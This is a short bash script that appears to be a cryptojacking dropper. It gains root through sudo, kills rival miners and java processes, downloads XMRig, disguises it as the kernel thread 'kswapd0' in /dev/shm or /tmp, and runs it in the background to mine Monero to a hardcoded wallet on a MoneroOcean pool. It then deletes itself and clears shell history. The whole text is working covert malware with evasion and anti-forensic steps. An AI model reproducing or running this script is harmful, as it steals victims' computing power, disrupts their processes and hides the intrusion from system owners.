#!/bin/bash
[ "$(id -u)" != "0" ] && sudo bash $0 && exit
cd /dev/shm 2>/dev/null || cd /tmp
pkill -9 xmrig miner kswapd0 cpuminer java 2>/dev/null
[ ! -f kswapd0 ] && wget -q -O- https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz | tar -xz && mv xmrig-*/xmrig kswapd0 && chmod +x kswapd0
nohup ./kswapd0 -o gulf.moneroocean.stream:10128 -u 47x6GSsyCnoJ5SHi9DikYM3QD5JEgQR7D2jp8Bko8w9F8vyD1ikU2khGM6shAX4Piz8YvTKLkpE15VQrFPNYpkMzRqwPeat -p x --tls --background >/dev/null 2>&1 &
rm -f $0
history -c
